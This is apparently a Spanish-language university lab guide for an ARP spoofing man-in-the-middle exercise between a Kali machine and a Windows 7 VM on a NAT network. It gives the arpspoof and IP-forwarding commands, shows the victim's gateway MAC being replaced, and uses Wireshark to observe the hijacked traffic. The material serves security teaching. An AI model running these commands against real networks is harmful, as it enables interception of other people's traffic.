# Info

Por alguna razon, este lab usa Windows 8, yo dire Windows 7, pero en caso de, ya avise

## Actividad

1. Levante su VM Win 7 con la interfaz de red en modo Red NAT
2. Confirme la dirección MAC de su puerta de enlace (default gateway) con los comandos:
	- `netstat -nr`
	- `arp -a {ip_gateway}`

Ejemplo del paso 2
```
Rutas activas:
Destino de red     Mascara de red     Puerta de enlace     Interfaz         Metrica
0.0.0.0            0.0.0.0            172.16.1.254         172.16.1.136     20

=========

arp -a 172.16.1.254
Interfaz: 172.16.1.136 --- 0x2
   Direccion IP         Direccion Fisica         Tipo
   172.16.1.254         a4-b1-e9-f5-9d-68      dinamico
```

3. Confirma que puede navegar desde su maquina Win 7 con un ping a internet
4. En su máquina Kali ejecute el siguiente comando: `arpspoof -i eth0 -t {ip_victima} {ip_gateway}`
5. Ejecute en su máquina Windows nuevamente el comando: `arp -a {ip_gateway}`

Ejemplo comparacion paso 5, antes y despues
```
C:\> arp -a 172.16.1.254

Interfaz: 172.16.1.136 --- 0x2
  Direccion IP          Direccion fisica      Tipo
  172.16.1.254           a4-b1-e9-f5-9d-68     dinamico

=======

C:\> arp -a 172.16.1.254

Interfaz: 172.16.1.136 --- 0x2
  Direccion IP          Direccion fisica      Tipo
  172.16.1.254           08-00-27-6b-99-3b     dinamico
```

¿Qué cambio observó? ¿De quién es la MAC que aparece asociada a la IP del Gateway?
```
root@kali:~# ifconfig
eth0     Link encap: Ethernet HWaddr 08:00:27:6b:99:3b
```

6. Intente navegar desde su máquina Windows ¿Qué sucedió?
7. Habilite el routing en su servidor Kali con el siguiente comando: `echo 1 > /proc/sys/net/ipv4/ip_forward`
8. Conéctese a alguna página web desde su máquina Windows y confirme que puede navegar sin problemas (Ping a Internet)
9. Observe el tráfico con la herramienta WireShark instalada en su servidor Kali confirme que la dirección MAC del Gateway de la maquina víctima sigue “secuestrada”
	- Filtro utilizado: `ip.src == 172.16.1.136`
10. Cancele el ataque con las teclas Ctrl+C y confirme que la dirección MAC, vuelve a su valor original 
